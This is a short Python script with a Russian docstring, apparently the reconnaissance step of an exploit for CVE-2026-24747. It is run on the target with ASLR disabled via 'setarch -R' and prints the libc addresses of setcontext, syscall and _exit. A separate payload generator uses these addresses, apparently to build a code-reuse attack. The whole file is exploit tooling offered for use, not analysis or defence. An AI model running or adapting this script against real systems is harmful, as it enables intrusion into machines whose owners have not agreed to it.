#!/usr/bin/env python3
"""
CVE-2026-24747 — разведка. Запускается ОДИН раз на таргете (под setarch -R!),
адреса фиксированы выключенным ASLR и одинаковы для любого процесса.
Выдаёт три адреса для --setctx/--syscall/--exit генератора.
Запуск: PYTHONHASHSEED=0 setarch -R .venv/bin/python recon.py
"""
import ctypes

libc = ctypes.CDLL("libc.so.6", use_errno=True)
for name in ("setcontext", "syscall", "_exit"):
    addr = ctypes.cast(getattr(libc, name), ctypes.c_void_p).value
    print(f"{name} {addr:#x}")
